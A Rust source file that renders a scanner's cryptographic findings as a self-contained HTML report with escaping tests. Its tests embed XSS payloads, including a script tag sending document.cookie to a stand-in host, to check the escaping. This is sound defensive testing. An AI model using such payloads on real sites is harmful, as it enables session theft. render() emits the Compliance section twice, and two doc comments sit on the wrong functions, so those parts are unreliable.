//! Standalone HTML report, styled for printing.
//!
//! The format an auditor forwards. SARIF goes into a pipeline and the JSON into
//! a script; this one is read by a person who was not at the terminal, and
//! printed to PDF for a file that outlives the scan.
//!
//! # Escaping is the security surface of this module
//!
//! Every other reporter emits data. This one emits a document a browser
//! executes. A finding carries an excerpt of the scanned source, which is
//! attacker-supplied the moment somebody scans a repository they did not
//! write: a file containing `<script>` would put that script inside a report
//! an auditor opens. Everything interpolated here goes through [`escape`],
//! including the values this project produces itself - a value that is safe
//! today stops being safe the day its provenance changes, and remembering
//! which is which is exactly the reasoning that fails.
//!
//! # Three constraints the styling answers to
//!
//! **No network.** No font service, no stylesheet host, no script. The CSS is
//! inline and the fonts are a stack ending on the platform default. The design
//! system names JetBrains Mono and Inter; they are used when installed and
//! nothing is fetched when they are not.
//!
//! **Printable.** The screen rendering is dark, per the design system. Printed,
//! a dark background is unreadable and empties a cartridge, so `@media print`
//! inverts to ink on white. Same document, two supports.
//!
//! **Never colour alone.** WCAG 2.1 AA, criterion 1.4.1: the verdict and the
//! severity are written next to the colour that carries them, so a report read
//! in greyscale or by a colour-blind reader loses nothing.
//!
//! # No timestamp
//!
//! Two scans of an unchanged tree produce byte-identical documents, and a test
//! in `pqc-scan` enforces it. A generation date would break that for a line
//! nobody needs: the report describes a state of the filesystem, not a moment.

use crate::report::{context_line, declaration_only_count, declaration_only_line, priority_counts};
use pqc_core::baseline::{BaselineDiff, BaselineStatus};
use pqc_core::compliance::{Assessment, Verdict};
use pqc_core::context::{ContextReport, MOSCA_FORMULA, PRIORITY_MATRIX};
use pqc_core::coverage::Coverage;
use pqc_core::error::CoreError;
use pqc_core::finding::{Finding, Severity};
use pqc_core::report::{ReportFormat, ReportGenerator, ReportInput};
use pqc_core::summary::Summary;
use std::fmt::Write as _;

const TOOL_NAME: &str = "pqc-scan";

/// Design system, as inline CSS.
///
/// Colours from the project palette. The print block is not a nicety: the
/// screen palette is dark, and a report is judged on the paper it lands on.
const STYLE: &str = "\
:root {
  --bg: #0a0e1a; --panel: #111827; --raised: #1a2332; --border: #1e293b;
  --text: #e2e8f0; --muted: #94a3b8;
  --cyan: #00d4ff; --green: #10b981; --amber: #f59e0b; --red: #ef4444;
  --bar: #2b4a63;
}
* { box-sizing: border-box; }
body {
  margin: 0; padding: 2rem;
  background: var(--bg); color: var(--text);
  font-family: Inter, -apple-system, BlinkMacSystemFont, 'Segoe UI', sans-serif;
  line-height: 1.5;
}
code, .mono {
  font-family: 'JetBrains Mono', ui-monospace, SFMono-Regular, Menlo, monospace;
}
h1 { font-size: 1.5rem; margin: 0 0 0.25rem; }
h2 { font-size: 1.05rem; margin: 2rem 0 0.75rem; color: var(--muted);
     text-transform: uppercase; letter-spacing: 0.05em; }
.provenance { color: var(--muted); margin: 0 0 1.5rem; }
.counts { display: flex; flex-wrap: wrap; gap: 0.5rem; padding: 0; margin: 0;
          list-style: none; }
.counts li { background: var(--panel); border: 1px solid var(--border);
             border-radius: 4px; padding: 0.5rem 0.75rem; }
.counts .value { font-size: 1.25rem; font-weight: 600; }
.counts .label { color: var(--muted); font-size: 0.85rem; }
table { width: 100%; border-collapse: collapse; }
th, td { text-align: left; padding: 0.5rem; border-bottom: 1px solid var(--border);
         vertical-align: top; }
th { color: var(--muted); font-weight: 600; font-size: 0.85rem;
     text-transform: uppercase; letter-spacing: 0.04em; }
tbody tr:nth-child(even) { background: var(--panel); }
.location { word-break: break-all; }
.evidence { display: block; margin-top: 0.35rem; padding: 0.35rem 0.5rem;
            background: var(--raised); border-radius: 3px; color: var(--muted);
            white-space: pre-wrap; word-break: break-all; }
.badge { display: inline-block; padding: 0.1rem 0.4rem; border-radius: 3px;
         font-size: 0.8rem; border: 1px solid currentColor; white-space: nowrap; }
.critical, .high, .non-compliant { color: var(--red); }
.medium, .undetermined { color: var(--amber); }
.low, .recommendation-not-met, .transitional { color: var(--cyan); }
.informational, .not-applicable { color: var(--muted); }
.compliant { color: var(--green); }
.empty { color: var(--muted); font-style: italic; }
.headline { display: flex; flex-wrap: wrap; gap: 0.75rem; padding: 0; margin: 0;
            list-style: none; }
.headline li { background: var(--panel); border: 1px solid var(--border);
               border-radius: 4px; padding: 0.75rem 1rem; min-width: 9rem; }
.headline .value { display: block; font-size: 1.75rem; font-weight: 600;
                   line-height: 1.2; }
.headline .label { color: var(--muted); font-size: 0.85rem; }
.headline .note { display: block; color: var(--muted); font-size: 0.8rem; }
/* Horizontal bars. One hue for the whole series: the primitive is named in the
   row, so colour carries no identity here and must not be read as a status. */
.plan { display: grid; grid-template-columns: auto 1fr auto; gap: 2px 0.75rem;
        align-items: center; }
.plan .name { font-size: 0.9rem; white-space: nowrap; }
.plan .track { min-width: 4rem; }
.plan .bar { display: block; height: 18px; background: var(--bar);
             border-radius: 0 4px 4px 0; }
.plan .count { font-variant-numeric: tabular-nums; }
footer { margin-top: 2rem; padding-top: 1rem; border-top: 1px solid var(--border);
         color: var(--muted); font-size: 0.85rem; }
@media print {
  /* Ink on white. The screen palette is dark, which most printers render as
     an unreadable page and an empty cartridge. */
  :root { --bg: #ffffff; --panel: #f5f5f5; --raised: #eeeeee;
          --border: #cccccc; --text: #111111; --muted: #444444;
          --cyan: #005f7a; --green: #0f6b4f; --amber: #8a5200; --red: #a11;
          --bar: #666666; }
  body { padding: 0; font-size: 11pt; }
  h2 { margin-top: 1.5rem; }
  tr { break-inside: avoid; }
  /* A bar whose fill the printer strips is a row of blank space. The count is
     written beside it either way, so the data survives regardless. */
  .plan .bar { print-color-adjust: exact; -webkit-print-color-adjust: exact; }
}";

/// Standalone HTML output.
pub(crate) struct HtmlReport;

impl ReportGenerator for HtmlReport {
    fn format(&self) -> ReportFormat {
        ReportFormat::Html
    }

    fn render(&self, input: &ReportInput<'_>) -> Result<String, CoreError> {
        let mut out = String::new();

        // write! to a String cannot fail; the Result is discarded rather than
        // unwrapped, which the workspace lints forbid.
        let _ = writeln!(
            out,
            "<!DOCTYPE html>\n<html lang=\"en\">\n<head>\n\
             <meta charset=\"utf-8\">\n\
             <meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">\n\
             <title>{TOOL_NAME} report</title>\n<style>\n{STYLE}\n</style>\n\
             </head>\n<body>"
        );

        let _ = writeln!(
            out,
            "<h1>Cryptographic inventory</h1>\n\
             <p class=\"provenance\">{} {} &middot; profile <span class=\"mono\">{}</span> \
             &middot; root <span class=\"mono\">{}</span></p>",
            escape(TOOL_NAME),
            escape(env!("CARGO_PKG_VERSION")),
            escape(&input.profile.to_string()),
            escape(input.scanned_root),
        );

        let summary = Summary::of(input.findings, input.assessment);
        write_headline(&mut out, &summary, input.findings.len());
        write_coverage(&mut out, input.coverage);
        write_components(&mut out, input.components);
        write_severity_counts(&mut out, input.findings);
        write_compliance_counts(
            &mut out,
            input.assessment,
            input.context,
            input.findings,
            input,
        );
        if let Some(diff) = input.progress.and_then(|p| p.baseline.as_ref()) {
            write_progress(&mut out, diff);
        }
        write_compliance_counts(
            &mut out,
            input.assessment,
            input.context,
            input.findings,
            input,
        );
        write_migration_plan(&mut out, &summary);
        write_findings(&mut out, input);

        let _ = writeln!(
            out,
            "<footer>Generated offline. This report contains the scanned \
             project's own code; treat it as you would that code. \
             Run with <span class=\"mono\">--anonymize</span> to strip paths \
             and excerpts before sharing.</footer>\n</body>\n</html>"
        );

        Ok(out)
    }
}

/// The three numbers a reader should carry away.
///
/// Deliberately not a single score. The count of files is the unit of work, the
/// count of findings the unit of observation, and the share of non-compliant
/// findings is written over its denominator because the denominator is what
/// makes it mean anything: it rises when compliant code is added and does not
/// move when a system is migrated.
fn write_headline(out: &mut String, summary: &Summary, findings: usize) {
    let _ = writeln!(out, "<h2>At a glance</h2>\n<ul class=\"headline\">");
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{}</span> \
         <span class=\"label\">files affected</span>\
         <span class=\"note\">the unit of migration work</span></li>",
        summary.files_touched()
    );
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{findings}</span> \
         <span class=\"label\">findings</span>\
         <span class=\"note\">observations, not jobs</span></li>"
    );
    if summary.has_evaluation() {
        let _ = writeln!(
            out,
            "<li><span class=\"value\">{} / {}</span> \
             <span class=\"label\">non-compliant</span>\
             <span class=\"note\">of the findings evaluated</span></li>",
            summary.non_compliant(),
            summary.evaluated()
        );
    } else {
        let _ = writeln!(
            out,
            "<li><span class=\"value\">&mdash;</span> \
             <span class=\"label\">non-compliant</span>\
             <span class=\"note\">no profile was applied</span></li>"
        );
    }
    let _ = writeln!(out, "</ul>");
}

/// What the walk opened, and what it walked past.
///
/// Placed second, right under the headline, because it qualifies everything
/// below it: an empty findings table over a tree the tool cannot parse reads
/// exactly like an empty table over a clean one, and only this section tells
/// them apart.
///
/// No percentage. A coverage ratio needs a denominator and there is no
/// defensible one - a tree with a vendored dependency directory would report a
/// few percent and alarm a reader about the shape of the repository rather than
/// about the scan. A count per extension names what is missing and points at
/// the fix.
///
/// Only the ten largest gaps are listed. A repository has a long tail of
/// extensions, and a table of forty rows stops being read; the total above it
/// stays exact.
fn write_coverage(out: &mut String, coverage: Option<&Coverage>) {
    let _ = writeln!(out, "<h2>What was analysed</h2>");
    let Some(coverage) = coverage else {
        let _ = writeln!(
            out,
            "<p class=\"empty\">Coverage was not measured for this run, so this report \
             cannot say what the scan did not open.</p>"
        );
        return;
    };
    if coverage.saw_nothing() {
        let _ = writeln!(
            out,
            "<p class=\"empty\">The walk found no file at all under the scanned root.</p>"
        );
        return;
    }

    let _ = writeln!(out, "<ul class=\"counts\">");
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{}</span> <span class=\"label\">files opened</span></li>",
        coverage.claimed()
    );
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{}</span> \
         <span class=\"label\">not analysed</span></li>",
        coverage.unclaimed()
    );
    if coverage.oversize() > 0 {
        let _ = writeln!(
            out,
            "<li class=\"undetermined\"><span class=\"value\">{}</span> \
             <span class=\"label\">over the {} MiB limit</span></li>",
            coverage.oversize(),
            pqc_scan::MAX_FILE_BYTES / (1024 * 1024)
        );
    }
    if coverage.unreadable() > 0 {
        let _ = writeln!(
            out,
            "<li class=\"undetermined\"><span class=\"value\">{}</span> \
             <span class=\"label\">unreadable</span></li>",
            coverage.unreadable()
        );
    }
    let _ = writeln!(out, "</ul>");

    let rows = coverage.by_extension();
    if rows.is_empty() {
        let _ = writeln!(
            out,
            "<p class=\"empty\">Every file under the root carries an extension this build \
             can open. That is not a guarantee that every one of them was parsed.</p>"
        );
        return;
    }

    let _ = writeln!(
        out,
        "<p>No detector in this build claims the following extensions. Files carrying \
         them were never opened, so nothing was found in them and nothing could be.</p>\n\
         <table>\n<thead><tr><th>Extension</th><th>Files not analysed</th></tr></thead>\n\
         <tbody>"
    );
    for (extension, count) in rows.into_iter().take(10) {
        let _ = writeln!(
            out,
            "<tr><td class=\"mono\">{}</td><td>{count}</td></tr>",
            escape(extension)
        );
    }
    let _ = writeln!(out, "</tbody>\n</table>");
}

/// Observations per primitive that has a migration target, as a bar per row.
///
/// The sizing of the work: "12 RSA, 8 ECDSA" is what a migration plan is costed
/// from, where a total of forty-five findings is not.
///
/// One hue for every bar. The primitive is named in its own row, so colour
/// carries no identity here, and a second hue would be read as a status next to
/// the severity and verdict badges - which is the one thing it must not mean.
///
/// Every bar is labelled with its count, so the chart needs no axis and no
/// hover layer: there is nothing a tooltip would add that the row does not
/// already state. That is what lets the section stay script-free.
fn write_migration_plan(out: &mut String, summary: &Summary) {
    let _ = writeln!(out, "<h2>Primitives to replace</h2>");
    let rows = summary.to_replace();
    let Some(largest) = rows.first().map(|row| row.1) else {
        let _ = writeln!(
            out,
            "<p class=\"empty\">No finding carries a migration target. Either nothing \
             was found, or the primitives observed have no replacement in the rule \
             base yet.</p>"
        );
        return;
    };

    let _ = writeln!(out, "<div class=\"plan\">");
    for (algorithm, count) in rows {
        // Integer arithmetic on two counts this program produced. `largest` is
        // non-zero because it comes from a row that exists, and the ratio is
        // capped at 100 by construction.
        let width = count.saturating_mul(100) / largest;
        let _ = writeln!(
            out,
            "<span class=\"name mono\">{}</span>\
             <span class=\"track\"><span class=\"bar\" style=\"width:{width}%\"></span></span>\
             <span class=\"count\">{count}</span>",
            escape(algorithm.as_str())
        );
    }
    let _ = writeln!(out, "</div>");
}

fn write_severity_counts(out: &mut String, findings: &[Finding]) {
    let _ = writeln!(out, "<h2>Findings by severity</h2>\n<ul class=\"counts\">");
    let _ = writeln!(
        out,
        "<li><span class=\"value\">{}</span> <span class=\"label\">total</span></li>",
        findings.len()
    );
    for severity in Severity::ALL {
        let count = findings
            .iter()
            .filter(|finding| finding.severity == severity)
            .count();
        let _ = writeln!(
            out,
            "<li class=\"{0}\"><span class=\"value\">{count}</span> \
             <span class=\"label\">{0}</span></li>",
            escape(severity.as_str())
        );
    }
    let _ = writeln!(out, "</ul>");
}

/// Verdict counts, or a sentence saying no profile could be applied.
///
/// A silent section would read as "nothing to report", which is the one thing
/// it must not say.
/// Baseline counts and the series over time (ADR-033).
fn write_progress(out: &mut String, diff: &BaselineDiff) {
    let _ = writeln!(out, "<h2>Progress</h2>");
    let _ = writeln!(
        out,
        "<p class=\"label\">Baseline {}: {} new, {} unchanged, {} fixed</p>",
        escape(&diff.file),
        diff.count(BaselineStatus::New),
        diff.count(BaselineStatus::Unchanged),
        diff.fixed.len()
    );
    let _ = writeln!(
        out,
        "<table><thead><tr><th>As of</th><th>Findings</th><th>Non-compliant</th></tr></thead><tbody>"
    );
    for entry in &diff.history {
        let _ = writeln!(
            out,
            "<tr><td>{}</td><td>{}</td><td>{}</td></tr>",
            escape(entry.as_of.as_deref().unwrap_or("?")),
            entry.findings,
            entry.non_compliant
        );
    }
    let _ = writeln!(out, "</tbody></table>");
}

fn write_compliance_counts(
    out: &mut String,
    assessment: Option<&Assessment>,
    context: Option<&ContextReport>,
    findings: &[Finding],
    input: &ReportInput<'_>,
) {
    let _ = writeln!(out, "<h2>Compliance</h2>");
    if let Some(assessment) = assessment {
        let declared = declaration_only_count(input, assessment);
        if declared > 0 {
            let _ = writeln!(
                out,
                "<p class=\"label\">{}</p>",
                escape(&declaration_only_line(declared, input.strict_declarations))
            );
        }
    }
    let Some(assessment) = assessment else {
        let _ = writeln!(
            out,
            "<p class=\"empty\">No compliance profile was evaluated for this run.</p>"
        );
        return;
    };
    if let Some(as_of) = assessment.as_of() {
        let _ = writeln!(
            out,
            "<p class=\"label\">{} evaluated as of {}</p>",
            escape(&assessment.profile().to_string()),
            escape(&as_of.to_string())
        );
    }
    if let Some(context) = context {
        let horizon = context.horizon.as_ref().map_or_else(
            || "no CRQC horizon set: no Mosca result".to_owned(),
            |h| format!("CRQC horizon z = {} years, source: {}", h.years, h.source),
        );
        let counts: Vec<String> = priority_counts(context, findings)
            .iter()
            .map(|(name, count)| format!("{count} {name}"))
            .collect();
        let _ = writeln!(
            out,
            "<p class=\"label\">Declared context: {} ({horizon}); priorities: {}</p>\n<p class=\"label\">{}</p>",
            escape(&context.file),
            escape(&counts.join(", ")),
            escape(MOSCA_FORMULA)
        );
        let _ = writeln!(out, "<p class=\"label\">{}</p>", escape(PRIORITY_MATRIX));
    }
    let _ = writeln!(out, "<ul class=\"counts\">");
    for verdict in Verdict::ALL {
        let _ = writeln!(
            out,
            "<li class=\"{0}\"><span class=\"value\">{1}</span> \
             <span class=\"label\">{0}</span></li>",
            escape(verdict.as_str()),
            assessment.count(verdict)
        );
    }
    let _ = writeln!(out, "</ul>");
}

fn write_findings(out: &mut String, input: &ReportInput<'_>) {
    let _ = writeln!(out, "<h2>Findings</h2>");
    if input.findings.is_empty() {
        let _ = writeln!(
            out,
            "<p class=\"empty\">No cryptographic material was found in the scanned tree. \
             That is not a clean bill of health: see the known limits of the tool.</p>"
        );
        return;
    }

    let _ = writeln!(
        out,
        "<table>\n<thead><tr>\
         <th>Location</th><th>Primitive</th><th>Severity</th>\
         <th>Verdict</th><th>Remediation</th></tr></thead>\n<tbody>"
    );

    for finding in input.findings {
        let verdict = input
            .assessment
            .and_then(|assessment| assessment.verdict(&finding.id));

        let _ = write!(
            out,
            "<tr>\n<td class=\"location mono\">{}",
            escape(&finding.location.to_string())
        );
        if let Some(evidence) = &finding.evidence {
            let _ = write!(out, "<code class=\"evidence\">{}</code>", escape(evidence));
        }
        let _ = writeln!(out, "</td>");

        let _ = write!(
            out,
            "<td class=\"mono\">{}",
            escape(finding.algorithm.as_str())
        );
        if finding.strength.is_known() {
            let _ = write!(
                out,
                "<br><span class=\"label\">{}</span>",
                escape(&finding.strength.to_string())
            );
        }
        let _ = writeln!(out, "</td>");

        let _ = writeln!(
            out,
            "<td><span class=\"badge {0}\">{0}</span> {1}</td>",
            escape(finding.severity.as_str()),
            finding.score.value()
        );

        match verdict {
            Some(verdict) => {
                let _ = write!(
                    out,
                    "<td><span class=\"badge {0}\">{0}</span>",
                    escape(verdict.as_str())
                );
                if let Some(e) = input
                    .assessment
                    .and_then(|assessment| assessment.evaluation(&finding.id))
                {
                    let deadline = e
                        .deadline
                        .map(|d| format!(", deadline {d}"))
                        .unwrap_or_default();
                    let _ = write!(
                        out,
                        "<br><span class=\"label\">[{}{}] {}</span><br><span class=\"label\">{}</span>",
                        escape(e.basis.as_str()),
                        escape(&deadline),
                        escape(&e.rationale),
                        escape(&e.reference)
                    );
                }
                if let Some(line) = input
                    .context
                    .and_then(|context| context_line(finding, context))
                {
                    let _ = write!(out, "<br><span class=\"label\">{}</span>", escape(&line));
                }
                let _ = writeln!(out, "</td>");
            }
            None => {
                let _ = writeln!(out, "<td class=\"empty\">not evaluated</td>");
            }
        }

        let profile_remediation = input
            .assessment
            .and_then(|assessment| assessment.evaluation(&finding.id))
            .and_then(|e| e.remediation.as_ref());
        match (&finding.remediation, profile_remediation) {
            (None, None) => {
                let _ = writeln!(out, "<td class=\"empty\">none</td>");
            }
            (finding_rem, profile_rem) => {
                let _ = write!(out, "<td>");
                if let Some(remediation) = finding_rem {
                    let _ = write!(
                        out,
                        "{}",
                        escape(&remediation.target.instruction(&finding.algorithm))
                    );
                    if let Some(caveat) = &remediation.caveat {
                        let _ = write!(out, "<br><span class=\"label\">{}</span>", escape(caveat));
                    }
                }
                if let Some(remediation) = profile_rem {
                    if finding_rem.is_some() {
                        let _ = write!(out, "<br>");
                    }
                    let _ = write!(
                        out,
                        "<span class=\"label\"><strong>{}:</strong> {}",
                        escape(&input.profile.to_string()),
                        escape(&remediation.recommendation)
                    );
                    if !remediation.reference.is_empty() {
                        let _ = write!(out, " ({})", escape(&remediation.reference));
                    }
                    let _ = write!(out, "</span>");
                }
                let _ = writeln!(out, "</td>");
            }
        }

        let _ = writeln!(out, "</tr>");
    }

    let _ = writeln!(out, "</tbody>\n</table>");
}

/// HTML text escaping, applied to everything interpolated into the document.
///
/// The five characters are those that change the meaning of markup. The
/// apostrophe is included even though the attributes here are double-quoted:
/// an escape function whose correctness depends on how its callers quote is a
/// function that breaks the day a caller changes.
/// Libraries named by dependency files, with their sourced facts (ADR-035).
///
/// Absent when no dependency file named a known library, so a report on a
/// tree without lockfiles does not grow an empty table.
fn write_components(out: &mut String, components: &[pqc_core::component::Component]) {
    if components.is_empty() {
        return;
    }
    let _ = writeln!(
        out,
        "<h2>Cryptographic libraries</h2>
<p>Named by dependency files (library table {}). A fact says what the library supports, not what this application negotiates.</p>
<table>
<thead><tr><th>File</th><th>Library</th><th>Ecosystem</th><th>Category</th><th>Sourced facts</th></tr></thead>
<tbody>",
        escape(pqc_rules::libraries::TABLE_VERSION)
    );
    for component in components {
        let mut facts = String::new();
        for (index, fact) in component.readiness.iter().enumerate() {
            let line = crate::components::sentence(component, index).unwrap_or_default();
            let condition = fact
                .condition
                .as_deref()
                .map(|text| format!(" ({})", escape(text)))
                .unwrap_or_default();
            let _ = write!(
                facts,
                "<div>{}{condition} <a href=\"{}\">source</a>, retrieved {}</div>",
                escape(&line),
                escape(&fact.source),
                escape(&fact.retrieved)
            );
        }
        if facts.is_empty() {
            facts.push_str("no sourced entry in the library table");
        }
        let _ = writeln!(
            out,
            "<tr><td>{}</td><td>{}</td><td>{}</td><td>{}</td><td>{facts}</td></tr>",
            escape(&component.location.to_string()),
            escape(&component.label()),
            escape(&component.ecosystem),
            escape(&component.category)
        );
    }
    let _ = writeln!(
        out,
        "</tbody>
</table>"
    );
}

fn escape(raw: &str) -> String {
    let mut escaped = String::with_capacity(raw.len());
    for character in raw.chars() {
        match character {
            '&' => escaped.push_str("&amp;"),
            '<' => escaped.push_str("&lt;"),
            '>' => escaped.push_str("&gt;"),
            '"' => escaped.push_str("&quot;"),
            '\'' => escaped.push_str("&#39;"),
            other => escaped.push(other),
        }
    }
    escaped
}

#[cfg(test)]
#[allow(clippy::expect_used)]
mod tests {
    use super::{escape, HtmlReport};
    use pqc_core::algorithm::{AlgorithmId, MigrationTarget};
    use pqc_core::compliance::{Assessment, ComplianceProfile, ComplianceRuleSet, Verdict};
    use pqc_core::coverage::Coverage;
    use pqc_core::detector::DetectorKind;
    use pqc_core::finding::{
        Finding, FindingId, KeyStrength, Location, Remediation, RiskScore, Severity,
    };
    use pqc_core::report::{ReportGenerator, ReportInput};
    use pqc_rules::StaticProfile;
    use std::num::NonZeroU32;
    use std::path::PathBuf;

    fn finding(evidence: Option<&str>) -> Finding {
        Finding {
            id: FindingId::new("PY-SHA-1-0001"),
            detector: DetectorKind::StaticSource,
            alternatives: Vec::new(),
            assumption: None,
            algorithm: AlgorithmId::new("SHA-1"),
            strength: KeyStrength::Unknown,
            location: Location {
                path: PathBuf::from("app.py"),
                line: NonZeroU32::new(18),
                column: NonZeroU32::new(12),
            },
            severity: Severity::High,
            score: RiskScore::new(70).expect("in range"),
            evidence: evidence.map(str::to_owned),
            remediation: Some(Remediation {
                target: MigrationTarget::Direct(AlgorithmId::new("SHA3-256")),
                command: None,
                caveat: None,
            }),
        }
    }

    fn render(findings: &[Finding]) -> String {
        let profile = ComplianceProfile::Anssi2026;
        let rules = StaticProfile::for_profile(&profile).expect("built-in profile");
        let mut assessment = Assessment::new(profile.clone());
        for finding in findings {
            assessment.record(
                finding.id.clone(),
                rules
                    .evaluate(finding)
                    .expect("a built-in table never conflicts"),
            );
        }
        HtmlReport
            .render(&ReportInput {
                findings,
                profile: &profile,
                assessment: Some(&assessment),
                coverage: None,
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail")
    }

    #[test]
    fn an_excerpt_cannot_inject_markup() {
        // The whole reason this module escapes. A scanned file is
        // attacker-supplied the moment somebody points the tool at a repository
        // they did not write, and this document is opened in a browser.
        let hostile = "<script>fetch('http://x/'+document.cookie)</script>";
        let document = render(&[finding(Some(hostile))]);
        assert!(
            !document.contains("<script>fetch"),
            "an excerpt reached the document as live markup"
        );
        assert!(
            document.contains("&lt;script&gt;fetch"),
            "the excerpt was dropped instead of escaped"
        );
        // The only <script> in the document must be none at all: this reporter
        // emits no script of its own, so the tag has no legitimate use here.
        assert!(!document.contains("<script"), "the report carries a script");
    }

    #[test]
    fn every_special_character_is_escaped() {
        assert_eq!(escape("a&b"), "a&amp;b");
        assert_eq!(escape("<i>"), "&lt;i&gt;");
        assert_eq!(escape("\"x\""), "&quot;x&quot;");
        assert_eq!(escape("it's"), "it&#39;s");
        assert_eq!(escape("plain"), "plain");
    }

    #[test]
    fn a_hostile_path_is_escaped_too() {
        // Paths come from the filesystem, which is no more trustworthy than
        // the file contents. A directory can be named with angle brackets.
        let mut crafted = finding(None);
        crafted.location.path = PathBuf::from("<img src=x onerror=alert(1)>.py");
        let document = render(&[crafted]);
        assert!(!document.contains("<img src=x"));
        assert!(document.contains("&lt;img src=x"));
    }

    #[test]
    fn the_document_is_self_contained() {
        // Zero network is a property of the tool, and a report that fetches a
        // font or a stylesheet on opening would break it on the auditor's
        // machine rather than on ours.
        let document = render(&[finding(Some("hashlib.sha1(x)"))]);
        for external in ["http://", "https://", "//fonts.", "<link", "@import"] {
            assert!(
                !document.contains(external),
                "the report reaches for {external}"
            );
        }
    }

    #[test]
    fn the_same_scan_renders_the_same_document() {
        // No timestamp, no counter, no ordering by hash map. Two runs over an
        // unchanged tree must be byte-identical, or a diff between two reports
        // is unreadable.
        let findings = [finding(Some("hashlib.sha1(x)"))];
        assert_eq!(render(&findings), render(&findings));
    }

    #[test]
    fn the_verdict_is_written_not_only_coloured() {
        // WCAG 2.1 AA, criterion 1.4.1. A report printed in greyscale must
        // still say what it concluded.
        let document = render(&[finding(None)]);
        assert!(document.contains("non-compliant"));
        assert!(document.contains("high"));
    }

    #[test]
    fn an_empty_scan_says_what_it_means() {
        let document = render(&[]);
        assert!(document.contains("No cryptographic material"));
        assert!(
            document.contains("not a clean bill of health"),
            "an empty report must not read as an all-clear"
        );
    }

    #[test]
    fn a_run_without_a_profile_says_so() {
        let profile = ComplianceProfile::Anssi2026;
        let document = HtmlReport
            .render(&ReportInput {
                findings: &[finding(None)],
                profile: &profile,
                assessment: None,
                coverage: None,
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");
        assert!(document.contains("No compliance profile was evaluated"));
        assert!(document.contains("not evaluated"));
    }

    #[test]
    fn the_headline_counts_files_not_only_findings() {
        // Three findings in one file are one job. A report that leads with the
        // finding count alone oversizes the work by the number of call sites.
        let mut second = finding(None);
        second.id = FindingId::new("PY-SHA-1-0002");
        let document = render(&[finding(None), second]);
        assert!(
            document.contains("files affected"),
            "the headline does not name the unit of work"
        );
        assert!(document.contains(">1</span> <span class=\"label\">files affected"));
    }

    #[test]
    fn the_share_is_written_over_its_denominator() {
        // "71 %" alone is a number whose meaning depends on a denominator the
        // reader cannot see.
        let document = render(&[finding(None)]);
        assert!(document.contains("1 / 1"));
        assert!(document.contains("of the findings evaluated"));
    }

    #[test]
    fn a_headline_without_a_profile_does_not_read_as_clean() {
        // Printing "0 non-compliant" for a run that evaluated nothing is the
        // worst possible summary: it looks like a pass.
        let profile = ComplianceProfile::Anssi2026;
        let document = HtmlReport
            .render(&ReportInput {
                findings: &[finding(None)],
                profile: &profile,
                assessment: None,
                coverage: None,
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");
        assert!(document.contains("no profile was applied"));
        assert!(!document.contains(">0</span> <span class=\"label\">non-compliant"));
    }

    #[test]
    fn the_plan_is_ordered_and_every_bar_is_labelled() {
        let mut rare = finding(None);
        rare.id = FindingId::new("PY-MD5-0001");
        rare.algorithm = AlgorithmId::new("MD5");
        let common = finding(None);
        let mut common_again = finding(None);
        common_again.id = FindingId::new("PY-SHA-1-0002");

        let document = render(&[common, common_again, rare]);
        let sha = document.find("SHA-1</span>").expect("SHA-1 row");
        let md5 = document.find("MD5</span>").expect("MD5 row");
        assert!(sha < md5, "the larger group must come first");
    }

    #[test]
    fn no_bar_is_wider_than_its_track() {
        // The width is a ratio of two counts this program produced; a bar past
        // 100% would overflow the grid column and push the count off the page.
        let document = render(&[finding(None)]);
        for fragment in document.split("style=\"width:").skip(1) {
            let width: usize = fragment
                .split('%')
                .next()
                .and_then(|value| value.parse().ok())
                .expect("a width is an integer percentage");
            assert!(width <= 100, "a bar reached {width}%");
        }
    }

    #[test]
    fn an_empty_plan_says_why_it_is_empty() {
        let document = render(&[]);
        assert!(document.contains("No finding carries a migration target"));
    }

    #[test]
    fn an_unmeasured_coverage_is_not_a_clean_one() {
        // The section must never be silent: a missing coverage figure and a
        // full one render the same empty table of findings otherwise.
        let document = render(&[finding(None)]);
        assert!(document.contains("What was analysed"));
        assert!(document.contains("cannot say what the scan did not open"));
    }

    #[test]
    fn the_gap_is_named_by_extension_not_by_a_ratio() {
        let mut coverage = Coverage::new();
        for _ in 0..412 {
            coverage.record_unclaimed("go");
        }
        coverage.record_claimed();
        let profile = ComplianceProfile::Anssi2026;
        let document = HtmlReport
            .render(&ReportInput {
                findings: &[],
                profile: &profile,
                assessment: None,
                coverage: Some(&coverage),
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");
        let section = document
            .split("<h2>What was analysed</h2>")
            .nth(1)
            .and_then(|rest| rest.split("<h2>").next())
            .expect("the coverage section");
        assert!(section.contains("412"));
        assert!(section.contains("go"));
        // The count is the whole point. A ratio would need a denominator this
        // tool cannot defend, so one appearing here would have been invented.
        assert!(
            !section.contains('%'),
            "a coverage ratio reached the report: {section}"
        );
    }

    #[test]
    fn an_unreadable_entry_is_reported_apart_from_a_missing_parser() {
        let mut coverage = Coverage::new();
        coverage.record_unreadable();
        let profile = ComplianceProfile::Anssi2026;
        let document = HtmlReport
            .render(&ReportInput {
                findings: &[],
                profile: &profile,
                assessment: None,
                coverage: Some(&coverage),
                components: &[],
                scanned_root: "/srv/app",
                context: None,
                progress: None,
                strict_declarations: false,
            })
            .expect("html rendering cannot fail");
        assert!(document.contains("unreadable"));
    }

    #[test]
    fn every_verdict_has_a_style() {
        // A verdict with no rule in the stylesheet renders as plain text: the
        // colour disappears silently while the table still looks complete.
        for verdict in Verdict::ALL {
            assert!(
                super::STYLE.contains(&format!(".{}", verdict.as_str())),
                "{} has no style",
                verdict.as_str()
            );
        }
        for severity in Severity::ALL {
            assert!(
                super::STYLE.contains(&format!(".{}", severity.as_str())),
                "{} has no style",
                severity.as_str()
            );
        }
    }
}
